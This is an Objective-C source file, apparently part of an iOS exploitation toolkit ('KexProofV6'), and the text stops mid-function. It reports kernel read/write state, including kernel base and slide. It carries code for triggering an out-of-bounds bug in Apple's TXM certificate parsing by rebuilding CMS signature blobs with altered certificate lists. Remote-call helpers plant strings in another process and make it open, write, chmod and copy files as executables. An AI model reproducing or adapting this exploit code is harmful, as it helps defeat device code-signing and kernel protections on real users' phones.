// Sources/Modules/KPDeviceInfoModule.m
#import "KPDeviceInfoModule.h"
#import "krw.h"
#import "target_profile.h"

#import "KPRootRemoteCallModule.h"
#import "KPStage3KernelHelpers.h"
#import "KPLog.h"

#import <CommonCrypto/CommonDigest.h>
#import <errno.h>
#import <fcntl.h>
#import <signal.h>
#import <dlfcn.h>
#import <sys/syscall.h>
#import <spawn.h>
#import <stdatomic.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/time.h>
#import <sys/sysctl.h>
#import <sys/utsname.h>
#import <sys/mman.h>
#import <sys/wait.h>
#import <time.h>
#import <unistd.h>

@interface KPDeviceInfoModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPDeviceInfoModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"device.info";
        _title = @"Device Info & KRW Profile";
        _subtitle = @"Model, build, uid/pid, Terminus profile & KRW state";
        _icon = @"iphone";
        _section = KPTestSectionDevice;
    }
    return self;
}

static NSString *KPDeviceSysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0 || size > 4096) {
        return @"unavailable";
    }
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"unavailable";
    }
    const char *bytes = data.bytes;
    size_t length = strnlen(bytes, size);
    NSString *value = [[NSString alloc] initWithBytes:bytes length:length encoding:NSUTF8StringEncoding];
    return value.length ? value : @"unavailable";
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString stringWithString:@"=== KexProofV6 Device Info ===\n"];
    [report appendFormat:@"Collected: %@\n", [NSDate date]];

    NSProcessInfo *process = NSProcessInfo.processInfo;
    NSOperatingSystemVersion version = process.operatingSystemVersion;
    NSString *versionString = [NSString stringWithFormat:@"%ld.%ld.%ld",
                               (long)version.majorVersion,
                               (long)version.minorVersion,
                               (long)version.patchVersion];

    struct utsname systemInfo = {0};
    NSString *machine = @"unavailable";
    if (uname(&systemInfo) == 0) {
        machine = [NSString stringWithUTF8String:systemInfo.machine] ?: @"unknown";
        [report appendFormat:@"Machine: %@\nKernel: %s\n", machine, systemInfo.version];
    } else {
        [report appendFormat:@"uname failed: %s\n", strerror(errno)];
    }

    NSString *build = KPDeviceSysctlString("kern.osversion");
    const KRWTargetProfile *profile = KRWTargetProfileFind(machine, build);
    [report appendFormat:@"iOS: %@ (%@)\n", versionString, build];
    [report appendFormat:@"Process: pid=%d uid=%d euid=%d gid=%d egid=%d\n",
     getpid(), getuid(), geteuid(), getgid(), getegid()];
    [report appendFormat:@"Terminus profile: %@\n", KRWTargetProfileName(profile)];
    [report appendFormat:@"KRW active: %@\n", krw_is_ready() ? @"YES" : @"NO"];
    if (krw_is_ready()) {
        KRWInfo info = krw_info();
        [report appendFormat:@"KRW base=0x%llx slide=0x%llx caps=0x%llx\n",
         (unsigned long long)info.kernelBase,
         (unsigned long long)info.kernelSlide,
         (unsigned long long)info.capabilities];
    }
    [report appendString:@"\nVERDICT: DEVICE_INFO_READY\n"];
    return report;
}

@end

// ============================================================================
#pragma mark - KPTXMWindowBugModule (TXM bit-reader L<4 OOB check, 24A446 only)

#include "KPTXMTriggerCerts.inc"

#pragma mark DER helpers (minimal, strict-bounded)

typedef struct {
    uint64_t tag;
    size_t tlvOff;
    size_t tlvLen;
    size_t contentOff;
    size_t contentLen;
} KPDerSpan;

static BOOL KPDerReadSpan(const uint8_t *base, size_t total, size_t startOff, KPDerSpan *out) {
    if (!base || !out || startOff >= total) return NO;
    size_t p = startOff;
    uint8_t b0 = base[p++];
    uint64_t tag = b0;
    if ((b0 & 0x1f) == 0x1f) {
        tag = 0;
        int count = 0;
        while (1) {
            if (p >= total || count >= 4) return NO;
            uint8_t b = base[p++];
            tag = (tag << 7) | (uint64_t)(b & 0x7f);
            count++;
            if (!(b & 0x80)) break;
        }
    }
    if (p >= total) return NO;
    uint8_t lb = base[p++];
    size_t contentLen = 0;
    if (!(lb & 0x80)) {
        contentLen = lb;
    } else {
        size_t n = (size_t)(lb & 0x7f);
        if (n == 0 || n > 4 || p + n > total) return NO;
        for (size_t i = 0; i < n; i++) {
            contentLen = (contentLen << 8) | base[p++];
        }
    }
    if (contentLen > total - p) return NO;
    out->tag = tag;
    out->tlvOff = startOff;
    out->tlvLen = (p + contentLen) - startOff;
    out->contentOff = p;
    out->contentLen = contentLen;
    return YES;
}

static size_t KPDerEncodeLen(uint8_t *out, size_t len) {
    if (len < 0x80) {
        out[0] = (uint8_t)len;
        return 1;
    }
    uint8_t tmp[8];
    size_t n = 0;
    size_t v = len;
    while (v > 0) {
        tmp[n++] = (uint8_t)(v & 0xff);
        v >>= 8;
    }
    out[0] = (uint8_t)(0x80 | n);
    for (size_t i = 0; i < n; i++) out[1 + i] = tmp[n - 1 - i];
    return 1 + n;
}

static NSData *KPDerMakeTLV(uint8_t tagByte, const uint8_t *content, size_t len) {
    uint8_t hdr[10];
    hdr[0] = tagByte;
    size_t ln = KPDerEncodeLen(hdr + 1, len);
    NSMutableData *m = [NSMutableData dataWithLength:1 + ln + len];
    uint8_t *dst = (uint8_t *)m.mutableBytes;
    memcpy(dst, hdr, 1 + ln);
    if (len > 0) memcpy(dst + 1 + ln, content, len);
    return m;
}

static BOOL KPCollectChildSpans(const uint8_t *base, size_t total, size_t contentOff,
                                size_t contentLen, NSMutableArray<NSValue *> *outOffsets) {
    size_t p = contentOff;
    size_t end = contentOff + contentLen;
    if (end > total) return NO;
    while (p < end) {
        KPDerSpan sp;
        if (!KPDerReadSpan(base, total, p, &sp)) return NO;
        if (sp.tlvLen == 0) return NO;
        [outOffsets addObject:[NSValue valueWithRange:NSMakeRange(sp.tlvOff, sp.tlvLen)]];
        p += sp.tlvLen;
    }
    return (p == end);
}

static BOOL KPXTFindSignedDataSpan(NSData *cms, KPDerSpan *outRoot, KPDerSpan *outSD) {
    const uint8_t *b = (const uint8_t *)cms.bytes;
    size_t total = cms.length;
    KPDerSpan root;
    if (!KPDerReadSpan(b, total, 0, &root)) return NO;
    if (root.tag != 0x30) return NO;
    NSMutableArray<NSValue *> *ch = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, ch)) return NO;
    for (NSValue *v in ch) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return NO;
        if (sp.tag != 0xa0) continue;
        KPDerSpan inner;
        if (KPDerReadSpan(b, total, sp.contentOff, &inner) && inner.tag == 0x30) {
            if (outRoot) *outRoot = root;
            if (outSD) *outSD = inner;
            return YES;
        }
    }
    return NO;
}

static BOOL KPXTExtractGenuineCertsAndUUID(NSData *cms, NSMutableArray<NSData *> **outCerts,
                                           NSString **outUUID, NSData **outEContent) {
    const uint8_t *b = (const uint8_t *)cms.bytes;
    size_t total = cms.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(cms, &root, &sd)) return NO;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return NO;

    NSMutableArray<NSData *> *certs = [NSMutableArray array];
    for (NSValue *v in sdCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return NO;
        if (sp.tag == 0xa0) {
            NSMutableArray<NSValue *> *certCh = [NSMutableArray array];
            if (KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, certCh)) {
                for (NSValue *cv in certCh) {
                    NSRange cr = cv.rangeValue;
                    KPDerSpan csp;
                    if (KPDerReadSpan(b, total, cr.location, &csp) && csp.tag == 0x30) {
                        [certs addObject:[NSData dataWithBytes:b + csp.tlvOff length:csp.tlvLen]];
                    }
                }
            }
        }
    }

    NSData *eContent = nil;
    for (NSValue *v in sdCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) continue;
        if (sp.tag != 0x30) continue;
        NSMutableArray<NSValue *> *eciCh = [NSMutableArray array];
        if (KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, eciCh)) {
            for (NSValue *ev in eciCh) {
                NSRange er = ev.rangeValue;
                KPDerSpan esp;
                if (!KPDerReadSpan(b, total, er.location, &esp) || esp.tag != 0xa0) continue;
                KPDerSpan oct;
                if (KPDerReadSpan(b, total, esp.contentOff, &oct) && oct.tag == 0x04) {
                    eContent = [NSData dataWithBytes:b + oct.contentOff length:oct.contentLen];
                }
            }
        }
        if (eContent) break;
    }

    NSString *uuid = nil;
    if (eContent.length) {
        NSString *xml = [[NSString alloc] initWithData:eContent encoding:NSUTF8StringEncoding];
        if (xml) {
            NSRange kr = [xml rangeOfString:@"<key>UUID</key>"];
            if (kr.location != NSNotFound) {
                NSRange sr = [xml rangeOfString:@"<string>" options:0 range:NSMakeRange(kr.location + kr.length, xml.length - (kr.location + kr.length))];
                if (sr.location != NSNotFound) {
                    NSUInteger sEnd = sr.location + sr.length;
                    NSRange er = [xml rangeOfString:@"</string>" options:0 range:NSMakeRange(sEnd, xml.length - sEnd)];
                    if (er.location != NSNotFound) {
                        uuid = [xml substringWithRange:NSMakeRange(sEnd, er.location - sEnd)];
                    }
                }
            }
        }
    }
    if (outCerts) *outCerts = certs;
    if (outUUID) *outUUID = uuid;
    if (outEContent) *outEContent = eContent;
    return YES;
}

static NSData *KPXTBuildCMSWithCertList(NSData *origCMS, NSArray<NSData *> *certList) {
    const uint8_t *b = (const uint8_t *)origCMS.bytes;
    size_t total = origCMS.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(origCMS, &root, &sd)) return nil;

    NSMutableData *certsBody = [NSMutableData data];
    for (NSData *c in certList) {
        if (c.length < 8 || ((const uint8_t *)c.bytes)[0] != 0x30) return nil;
        KPDerSpan cs;
        if (!KPDerReadSpan((const uint8_t *)c.bytes, c.length, 0, &cs) || cs.tlvLen != c.length) return nil;
        [certsBody appendData:c];
    }
    NSData *certsA0 = KPDerMakeTLV(0xa0, (const uint8_t *)certsBody.bytes, certsBody.length);

    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return nil;
    NSMutableData *sdBody = [NSMutableData data];
    BOOL replaced = NO;
    NSInteger fallbackInsertAfter = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        NSRange r = [sdCh[i] rangeValue];
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0x30 && i >= 2 && fallbackInsertAfter < 0) fallbackInsertAfter = (NSInteger)i;
        if (sp.tag == 0xa0 && !replaced) {
            [sdBody appendData:certsA0];
            replaced = YES;
            continue;
        }
        [sdBody appendBytes:b + r.location length:r.length];
    }
    if (!replaced) {
        if (fallbackInsertAfter < 0) return nil;
        sdBody = [NSMutableData data];
        for (NSUInteger i = 0; i < sdCh.count; i++) {
            NSRange r = [sdCh[i] rangeValue];
            [sdBody appendBytes:b + r.location length:r.length];
            if ((NSInteger)i == fallbackInsertAfter) [sdBody appendData:certsA0];
        }
    }
    NSData *newSD = KPDerMakeTLV(0x30, (const uint8_t *)sdBody.bytes, sdBody.length);
    NSData *newA0 = KPDerMakeTLV(0xa0, (const uint8_t *)newSD.bytes, newSD.length);

    NSMutableArray<NSValue *> *rootCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, rootCh)) return nil;
    NSMutableData *ciBody = [NSMutableData data];
    BOOL ciReplaced = NO;
    for (NSValue *v in rootCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !ciReplaced) {
            [ciBody appendData:newA0];
            ciReplaced = YES;
        } else {
            [ciBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!ciReplaced) [ciBody appendData:newA0];
    return KPDerMakeTLV(0x30, (const uint8_t *)ciBody.bytes, ciBody.length);
}

static NSUInteger KPXTCountCertsInCMS(NSData *cms) {
    NSMutableArray<NSData *> *certs = nil;
    if (!KPXTExtractGenuineCertsAndUUID(cms, &certs, nil, nil)) return NSUIntegerMax;
    return certs.count;
}

static NSData *KPXTBlob(const uint8_t *p, size_t n) {
    return [NSData dataWithBytes:p length:n];
}




#pragma mark v4 NIST curve orders
static const uint8_t kXT4Q256[32] = { 0xff, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xbc, 0xe6, 0xfa, 0xad, 0xa7, 0x17, 0x9e, 0x84, 0xf3, 0xb9, 0xca, 0xc2, 0xfc, 0x63, 0x25, 0x51 };
static const uint8_t kXT4Q384[48] = { 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xc7, 0x63, 0x4d, 0x81, 0xf4, 0x37, 0x2d, 0xdf, 0x58, 0x1a, 0x0d, 0xb2, 0x48, 0xb0, 0xa7, 0x7a, 0xec, 0xec, 0x19, 0x6a, 0xcc, 0xc5, 0x29, 0x73 };
static const uint8_t kXT4Q521[66] = { 0x01, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xfa, 0x51, 0x86, 0x87, 0x83, 0xbf, 0x2f, 0x96, 0x6b, 0x7f, 0xcc, 0x01, 0x48, 0xf7, 0x09, 0xa5, 0xd0, 0x3b, 0xb5, 0xc9, 0xb8, 0x89, 0x9c, 0x47, 0xae, 0xbb, 0x6f, 0xb7, 0x1e, 0x91, 0x38, 0x64, 0x09 };



#pragma mark v4 logging, fsync & bignum helpers (prefixed KPXT4 to avoid symbol collisions)

static NSString *KPXT4DocumentsDir(void) {
    NSString *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    return d.length ? d : NSTemporaryDirectory();
}

static NSString *KPXT4TracePath(void) {
    return [KPXT4DocumentsDir() stringByAppendingPathComponent:@"txm_bug_trace.log"];
}

static void KPXT4FsyncDir(NSString *dirPath) {
    int dfd = open(dirPath.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (dfd >= 0) {
        fsync(dfd);
        close(dfd);
    }
}

static BOOL KPXT4WriteSmallSync(NSString *path, NSData *data) {
    int fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd < 0) return NO;
    size_t left = data.length;
    const uint8_t *p = (const uint8_t *)data.bytes;
    while (left > 0) {
        ssize_t w = write(fd, p, left);
        if (w <= 0) { close(fd); return NO; }
        p += w;
        left -= (size_t)w;
    }
    fsync(fd);
    close(fd);
    return YES;
}

static void KPXT4WriteTraceSync(NSString *line) {
    NSString *payload = [line hasSuffix:@"\n"] ? line : [line stringByAppendingString:@"\n"];
    NSData *d = [payload dataUsingEncoding:NSUTF8StringEncoding];
    if (!d.length) return;
    int fd = open(KPXT4TracePath().fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
    if (fd >= 0) {
        const uint8_t *p = (const uint8_t *)d.bytes;
        size_t left = d.length;
        while (left > 0) {
            ssize_t w = write(fd, p, left);
            if (w <= 0) break;
            p += w;
            left -= (size_t)w;
        }
        fsync(fd);
        close(fd);
    }
}

static void KPXT4Out(NSMutableString *report, NSString *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    if (report) [report appendFormat:@"%@\n", line];
    KPXT4WriteTraceSync(line);
}

static void KPXT4SetDurableStage(NSString *stage) {
    NSString *p = [KPXT4DocumentsDir() stringByAppendingPathComponent:@"txm_bug_stage.txt"];
    NSData *d = [[stage stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    KPXT4WriteSmallSync(p, d);
    KPXT4FsyncDir(KPXT4DocumentsDir());
    KPXT4WriteTraceSync([NSString stringWithFormat:@"[durable] %@", stage]);
}

static NSString *KPXT4SysctlStr(const char *name) {
    char buf[256];
    size_t sz = sizeof(buf);
    if (sysctlbyname(name, buf, &sz, NULL, 0) != 0) return @"(err)";
    buf[sizeof(buf) - 1] = 0;
    return [NSString stringWithUTF8String:buf] ?: @"(nil)";
}

static NSString *KPXT4HexShort(const uint8_t *p, size_t n) {
    NSMutableString *s = [NSMutableString stringWithCapacity:n * 2];
    for (size_t i = 0; i < n; i++) [s appendFormat:@"%02x", p[i]];
    return s;
}

static NSString *KPXT4DataShortHex(NSData *d, size_t maxN) {
    if (!d.length) return @"(empty)";
    size_t n = MIN(d.length, maxN);
    return KPXT4HexShort((const uint8_t *)d.bytes, n);
}

static int KPXT4BigCmp(const uint8_t *a, const uint8_t *b, size_t n) {
    for (size_t i = 0; i < n; i++) {
        if (a[i] != b[i]) return a[i] < b[i] ? -1 : 1;
    }
    return 0;
}

static void KPXT4BigSub(uint8_t *a, const uint8_t *b, size_t n) {
    int br = 0;
    for (size_t i = n; i > 0; i--) {
        int d = (int)a[i - 1] - (int)b[i - 1] - br;
        if (d < 0) { d += 256; br = 1; } else br = 0;
        a[i - 1] = (uint8_t)d;
    }
}

static void KPXT4DigestModQ(const uint8_t *digest, size_t dlen, const uint8_t *q, size_t qlen, uint8_t *outQ) {
    memset(outQ, 0, qlen);
    for (size_t i = 0; i < dlen; i++) {
        uint8_t byte = digest[i];
        for (int bit = 7; bit >= 0; bit--) {
            uint8_t carry = 0;
            for (size_t j = qlen; j > 0; j--) {
                uint16_t v = ((uint16_t)outQ[j - 1] << 1) | carry;
                carry = (uint8_t)(v >> 8);
                outQ[j - 1] = (uint8_t)(v & 0xff);
            }
            outQ[qlen - 1] |= (uint8_t)((byte >> bit) & 1);
            if (carry || KPXT4BigCmp(outQ, q, qlen) >= 0) {
                KPXT4BigSub(outQ, q, qlen);
            }
        }
    }
}

static NSData *KPXT4DerMakeBigInt(const uint8_t *be, size_t len) {
    if (!be || !len) return nil;
    size_t i = 0;
    while (i + 1 < len && be[i] == 0) i++;
    NSMutableData *body = [NSMutableData data];
    if (be[i] & 0x80) {
        uint8_t z = 0;
        [body appendBytes:&z length:1];
    }
    [body appendBytes:be + i length:len - i];
    return KPDerMakeTLV(0x02, (const uint8_t *)body.bytes, body.length);
}


typedef struct {
    KPRSession *s;
    int64_t fnAdjust;
    uint64_t bufBase;
    uint64_t setjmpFn;
    uint64_t memsetFn;
    uint64_t openFn;
    uint64_t closeFn;
    uint64_t readFn;
    uint64_t writeFn;
    uint64_t mkdirFn;
    uint64_t chmodFn;
    uint64_t killFn;
    uint64_t accessFn;
} KPXTLd;

static uint64_t KPXT_LdFn(KPXTLd *ctx, const char *name) {
    return KPRTargetFn(KPRFnAddr(name), ctx->fnAdjust);
}

static BOOL KPXT_LdOpenWriteClose(KPXTLd *ctx, uint64_t pathAddr, const uint8_t *bytes, size_t len,
                                  int mode, NSMutableString *ioReport, NSString **errOut) {
    uint64_t oa[3] = { pathAddr, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), (uint64_t)mode };
    uint64_t oraw = 0;
    if (!KPRSessionCall(ctx->s, ctx->openFn, oa, 3, NULL, 0, 6000, &oraw, ioReport, "txm.open")) {
        if (errOut) *errOut = @"open call failed";
        return NO;
    }
    int32_t fd = KPRRetInt32(oraw);
    if (fd < 0) {
        if (errOut) *errOut = [NSString stringWithFormat:@"open ret=%d", fd];
        return NO;
    }
    BOOL ok = YES;
    NSString *why = nil;
    @try {
        size_t off = 0;
        while (off < len) {
            uint64_t wa[3] = { (uint64_t)(int64_t)fd, ctx->bufBase + 0x12000 + off, (uint64_t)(len - off) };
            uint64_t wraw = 0;
            if (!KPRSessionCall(ctx->s, ctx->writeFn, wa, 3, NULL, 0, 8000, &wraw, ioReport, "txm.write")) {
                ok = NO; why = @"write call failed"; break;
            }
            int64_t wn = (int64_t)(int32_t)KPRRetInt32(wraw);
            if (wn <= 0) {
                ok = NO; why = [NSString stringWithFormat:@"write ret=%lld off=%zu", (long long)wn, off];
                break;
            }
            off += (size_t)wn;
        }
        if (ok && off != len) {
            ok = NO;
            why = [NSString stringWithFormat:@"short write %zu/%zu", off, len];
        }
    } @finally {
        uint64_t ca[1] = { (uint64_t)(int64_t)fd };
        uint64_t craw = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, ca, 1, NULL, 0, 6000, &craw, ioReport, "txm.close");
    }
    if (!ok && errOut) *errOut = why ?: @"write failed";
    (void)bytes;
    return ok;
}

static BOOL KPXT_LdWriteData(KPXTLd *ctx, NSString *path, NSData *data, int mode, NSMutableString *ioReport) {
    const char *cp = path.UTF8String;
    if (!cp || strlen(cp) >= 3800) return NO;
    uint64_t pathAddr = ctx->bufBase + 0x10000;
    uint64_t dataSlot = ctx->bufBase + 0x12000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathAddr, cp, ioReport, "txm.path")) return NO;
    size_t len = data.length;
    if (len > 0x4b000) return NO;
    if (len > 0) {
        if (!KPRPlantBytes(ctx->s, ctx->setjmpFn, dataSlot, data.bytes, len, ioReport, "txm.plant")) return NO;
    }
    return KPXT_LdOpenWriteClose(ctx, pathAddr, NULL, len, mode, ioReport, nil);
}

static BOOL KPXT_LdMkdirChmod(KPXTLd *ctx, NSString *dir, int mode, NSMutableString *ioReport) {
    NSArray<NSString *> *parts = [dir pathComponents];
    NSMutableString *cur = [NSMutableString string];
    for (NSString *part in parts) {
        if (!part.length || [part isEqualToString:@"/"]) continue;
        [cur appendFormat:@"/%@", part];
        uint64_t paddr = ctx->bufBase + 0x10000;
        const char *cp = cur.UTF8String;
        if (strlen(cp) >= 3800) return NO;
        if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, cp, ioReport, "txm.mkdir_p")) return NO;
        uint64_t ma[2] = { paddr, (uint64_t)mode };
        uint64_t mr = 0;
        KPRSessionCall(ctx->s, ctx->mkdirFn, ma, 2, NULL, 0, 6000, &mr, ioReport, "txm.mkdir");
    }
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, dir.UTF8String, ioReport, "txm.chmod_p")) return NO;
    uint64_t ca[2] = { paddr, (uint64_t)mode };
    uint64_t cr = 0;
    if (!KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 6000, &cr, ioReport, "txm.chmod")) return NO;
    return KPRRetInt32(cr) == 0;
}

static BOOL KPXT_LdFileExists(KPXTLd *ctx, NSString *path, NSMutableString *ioReport) {
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm.acc_p")) return NO;
    uint64_t aa[2] = { paddr, 0 };
    uint64_t ar = 0;
    if (!KPRSessionCall(ctx->s, ctx->accessFn, aa, 2, NULL, 0, 5000, &ar, ioReport, "txm.access")) return NO;
    return KPRRetInt32(ar) == 0;
}

static BOOL KPXT_LdCopyDataFile(KPXTLd *ctx, NSString *src, NSString *dst, size_t srcSize, NSMutableString *ioReport) {
    uint64_t pathA = ctx->bufBase + 0x10000;
    uint64_t pathB = ctx->bufBase + 0x11000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathA, src.UTF8String, ioReport, "txm.cp_src")) return NO;
    uint64_t oa1[3] = { pathA, 0, 0 };
    uint64_t or1 = 0;
    if (!KPRSessionCall(ctx->s, ctx->openFn, oa1, 3, NULL, 0, 6000, &or1, ioReport, "txm.cp_open_src")) return NO;
    int32_t sfd = KPRRetInt32(or1);
    if (sfd < 0) return NO;

    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pathB, dst.UTF8String, ioReport, "txm.cp_dst")) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm.cp_cl1");
        return NO;
    }
    uint64_t oa2[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0755 };
    uint64_t or2 = 0;
    KPRSessionCall(ctx->s, ctx->openFn, oa2, 3, NULL, 0, 6000, &or2, ioReport, "txm.cp_open_dst");
    int32_t dfd = KPRRetInt32(or2);
    if (dfd < 0) {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm.cp_cl2");
        return NO;
    }

    size_t total = 0;
    BOOL ok = YES;
    uint64_t dataSlot = ctx->bufBase + 0x12000;
    @try {
        for (int chunk = 0; chunk < 1024; chunk++) {
            uint64_t ra[3] = { (uint64_t)(int64_t)sfd, dataSlot, 0x10000 };
            uint64_t rr = 0;
            if (!KPRSessionCall(ctx->s, ctx->readFn, ra, 3, NULL, 0, 8000, &rr, ioReport, "txm.cp_read")) {
                ok = NO; break;
            }
            int64_t nr = (int64_t)(int32_t)KPRRetInt32(rr);
            if (nr <= 0) break;
            size_t off = 0;
            while (off < (size_t)nr) {
                uint64_t wa[3] = { (uint64_t)(int64_t)dfd, dataSlot + off, (uint64_t)((size_t)nr - off) };
                uint64_t wr = 0;
                if (!KPRSessionCall(ctx->s, ctx->writeFn, wa, 3, NULL, 0, 8000, &wr, ioReport, "txm.cp_write")) {
                    ok = NO; break;
                }
                int64_t wn = (int64_t)(int32_t)KPRRetInt32(wr);
                if (wn <= 0) { ok = NO; break; }
                off += (size_t)wn;
            }
            if (!ok) break;
            total += (size_t)nr;
            if (srcSize > 0 && total >= srcSize) break;
        }
    } @finally {
        uint64_t c1[1] = { (uint64_t)(int64_t)sfd };
        uint64_t cr1 = 0, cr2 = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, c1, 1, NULL, 0, 5000, &cr1, ioReport, "txm.cp_cl_s");
        uint64_t c2[1] = { (uint64_t)(int64_t)dfd };
        KPRSessionCall(ctx->s, ctx->closeFn, c2, 1, NULL, 0, 5000, &cr2, ioReport, "txm.cp_cl_d");
        uint64_t ca[2] = { pathB, 0755 };
        KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 5000, &cr2, ioReport, "txm.cp_chmod");
    }
    return ok && total == srcSize;
}




#pragma mark v4 X.509 cert field extraction, clone & chain-edge pair finder

static NSDictionary *KPXT4ExtractCertDict(NSData *cert) {
    const uint8_t *b = (const uint8_t *)cert.bytes;
    size_t total = cert.length;
    KPDerSpan cRoot;
    if (!KPDerReadSpan(b, total, 0, &cRoot) || cRoot.tag != 0x30 || cRoot.tlvLen != total) return nil;
    NSMutableArray<NSValue *> *cCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, cRoot.contentOff, cRoot.contentLen, cCh) || cCh.count < 3) return nil;
    KPDerSpan tbsSp, saSp, svSp;
    if (!KPDerReadSpan(b, total, [cCh[0] rangeValue].location, &tbsSp) || tbsSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [cCh[1] rangeValue].location, &saSp) || saSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [cCh[2] rangeValue].location, &svSp) || svSp.tag != 0x03 || svSp.contentLen < 2) return nil;

    NSMutableArray<NSValue *> *tCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, tbsSp.contentOff, tbsSp.contentLen, tCh) || tCh.count == 0) return nil;
    KPDerSpan sp0;
    if (!KPDerReadSpan(b, total, [tCh[0] rangeValue].location, &sp0)) return nil;
    NSUInteger idxSerial = (sp0.tag == 0xa0) ? 1 : 0;
    if (idxSerial + 5 >= tCh.count) return nil;
    KPDerSpan serSp, tsaSp, issSp, subSp, spkiSp;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial] rangeValue].location, &serSp) || serSp.tag != 0x02) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 1] rangeValue].location, &tsaSp) || tsaSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 2] rangeValue].location, &issSp) || issSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 4] rangeValue].location, &subSp) || subSp.tag != 0x30) return nil;
    if (!KPDerReadSpan(b, total, [tCh[idxSerial + 5] rangeValue].location, &spkiSp) || spkiSp.tag != 0x30) return nil;

    NSMutableArray<NSValue *> *saCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, saSp.contentOff, saSp.contentLen, saCh) || saCh.count < 1) return nil;
    KPDerSpan saOid;
    if (!KPDerReadSpan(b, total, [saCh[0] rangeValue].location, &saOid) || saOid.tag != 0x06) return nil;
    NSData *saOIDData = [NSData dataWithBytes:b + saOid.contentOff length:saOid.contentLen];

    NSMutableArray<NSValue *> *spkiCh = [NSMutableArray array];
    NSData *curveOIDData = [NSData data];
    size_t pubKeyBitStrContentLen = 0;
    if (KPCollectChildSpans(b, total, spkiSp.contentOff, spkiSp.contentLen, spkiCh) && spkiCh.count >= 2) {
        KPDerSpan algSp, bitSp;
